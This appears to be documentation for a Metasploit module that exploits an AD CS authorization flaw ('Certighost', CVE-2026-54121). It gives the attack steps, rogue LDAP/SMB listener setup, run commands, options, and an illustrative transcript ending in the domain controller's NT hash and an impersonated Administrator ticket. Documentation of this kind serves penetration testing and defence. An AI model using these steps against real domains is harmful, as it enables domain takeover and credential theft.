## Vulnerable Application

This module targets an improper authorization vulnerability in Active Directory
Certificate Services (AD CS) known as **Certighost** (CVE-2026-54121). A
low-privileged domain user can nudge the CA into issuing a certificate that
binds a Domain Controller (DC) computer account by injecting attacker-controlled
`cdc` (client DC) and `rmd` (remote domain) request attributes at enrollment
time. Because the CA does not verify that the `cdc` target is a legitimate DC,
it performs an identity lookup ("chases") against an attacker-controlled host
and issues a certificate for the target DC. That certificate is then usable with
PKINIT to obtain a TGT for the DC account, from which the DC's NT hash and an
impersonated TGS can be recovered - the same post-issuance flow as Certifried
(CVE-2022-26923).

The module walks the following steps:

1. Check the current user's `ms-DS-MachineAccountQuota` permits a computer account
1. Create a computer account
1. Discover domain info (domain SID, GUID, target DC identity) via LDAP
1. Establish a Netlogon secure channel with the DC for NTLM validation
1. Start rogue LDAP and SMB/LSA listeners on `ROGUE_HOST`
1. Request a certificate for the new computer account, injecting the malicious
   `cdc` and `rmd` request attributes so the CA chases to `ROGUE_HOST`
1. The rogue LDAP server answers the CA's RootDSE and DC principal search with
   the target DC's identity (sAMAccountName, objectSid, dNSHostName,
   SERVER_TRUST_ACCOUNT userAccountControl)
1. The rogue SMB/LSA server handles the CA's LsarOpenPolicy and
   LsarQueryInformationPolicy calls, returning domain DNS/SID info
1. NTLM authentication from the CA is validated via the Netlogon secure channel
   (NetrLogonSamLogonWithFlags) to obtain a session key for SMB signing and
   LDAP SASL sealing
1. Authenticate to the KDC as the DC computer account with the issued cert (PKINIT)
1. Retrieve the DC account's NT hash from the PAC's PAC_CREDENTIAL_INFO buffer
1. Escalate by S4U2Self-requesting a TGS impersonating a privileged domain user
1. Delete the computer account

### Setup

Standing up a vulnerable AD CS instance follows the same procedure as the
Certifried module documentation (`cve_2022_26923_certifried.md`), with two
additions:

* The CA must be patched _below_ the Certighost fix so it still honours the
  `cdc`/`rmd` request attributes without validating them.
* `ROGUE_HOST` must be an address the CA can reach on `ROGUE_LDAP_PORT` and
  `ROGUE_LSA_PORT`. In a lab, the attacker box on the same subnet is fine; the
  CA must be able to complete the chase lookup against it.

## Verification Steps

1. `use admin/dcerpc/cve_2026_54121_certighost`
1. `set RHOSTS <DC IP>`
1. `set USERNAME <low-priv domain user>`
1. `set PASSWORD <password>`
1. `set DOMAIN <FQDN domain name>`
1. `set DC_NAME <DC hostname>`
1. `set CA <CA name>`
1. `set ROGUE_HOST <attacker IP reachable from the CA>`
1. `run`
1. The module creates a machine account, starts rogue LDAP/SMB listeners,
   requests a certificate with the malicious chase attributes, and waits for
   the CA to connect back. Once the CA issues the certificate, the module
   continues with PKINIT and privilege escalation.

**Verification status:** the above describes the code's intended flow, confirmed
by lint and the module's unit-test suite. It has **not yet been confirmed by a
live end-to-end run** against a real CA. Update this section with real output
once that run completes.

## Options

### DC_NAME

Hostname of the domain controller to impersonate. Passed to LDAP / Kerberos
lookups and used as the target for the impersonated TGS. Required.

### ROGUE_HOST

Address the rogue directory listeners will bind to. The CA must be able to
reach this host on `ROGUE_LDAP_PORT` and `ROGUE_LSA_PORT`. Required.

### ROGUE_LDAP_PORT / ROGUE_LSA_PORT

Ports for the two rogue chase listeners. Default `389` and `445`. Only override
these when running multiple modules on the same host or when non-standard ports
are required by network topology.

### SPN

Optional. Service Principal Name for an additional TGS request in the `PRIVESC`
action, in `service/host.fqdn` form. Regardless of this option, a
`cifs/<DC_NAME>.<DOMAIN>` TGS is always requested so the module can clean up
the temporary computer account.

### IMPERSONATE

The user whose identity to request via S4U2Self in the `PRIVESC` action.
Defaults to `Administrator`.

## Actions

### PRIVESC (default)

Full attack: request the cert, PKINIT for the DC's TGT, dump the DC NT hash,
S4U2Self a TGS impersonating `IMPERSONATE`.

### AUTHENTICATE

Request the cert and PKINIT to a TGT + dump the NT hash. Stops before the
S4U2Self impersonation.

### REQUEST_CERT

Request the cert only. Does not attempt PKINIT.

## Scenarios

### Expected flow against an unpatched AD CS lab (NOT YET VERIFIED)

**The transcript below is illustrative, not a captured run.** The rogue LDAP and
SMB/LSA responders were implemented by porting a public proof-of-concept's
protocol handling (see "Credits"/references), and the module's lint and
unit-test suite pass, but **no live end-to-end run against a real CA has
completed yet.** The sequence below is the code's intended behaviour, not
confirmed output. Replace this section with a real captured transcript, and
remove this notice, once a live run actually completes.

```
msf6 auxiliary(admin/dcerpc/cve_2026_54121_certighost) > run rhosts=<DC_IP> username=<user> password=<pass> domain=contoso.local dc_name=DC01 ca=contoso-DC01-CA rogue_host=<attacker_ip>
[*] Requesting the ms-DS-MachineAccountQuota value to see if we can add any computer accounts...
[+] Successfully authenticated to LDAP (DC01.contoso.local:636)
[*] Creating computer account WKSTA-JDX58$
[*] Discovering domain info for rogue responders...
[+] Netlogon oracle ready for NTLM validation
[+] Rogue LDAP listening on <attacker_ip>:389
[+] Rogue SMB/LSA listening on <attacker_ip>:445
[*] Waiting for CA to chase...
[*] Requesting certificate from contoso-DC01-CA with cdc=<attacker_ip> rmd=contoso.local
[+] Rogue LDAP: BindResponse sent (success)
[+] Rogue LDAP: NTLM challenge sent
[+] Rogue LDAP: NTLM auth success
[+] Rogue LDAP: SearchResponse sent (1 entries)
[+] Rogue SMB: NegotiateResponse sent
[+] Rogue SMB: Session established with CA
[+] Rogue SMB: LSA policy handle issued
[+] Certificate issued for DC01$
[*] Stopping rogue chase responders
[*] Authenticating with PKINIT...
[+] Got TGT for DC01$@CONTOSO.LOCAL
[+] DC NT hash: <hash>
[*] Getting TGS impersonating Administrator@contoso.local (SPN: cifs/DC01.contoso.local)
[+] TGS granted
[*] Deleting the computer account WKSTA-JDX58$
[*] Auxiliary module execution completed
```
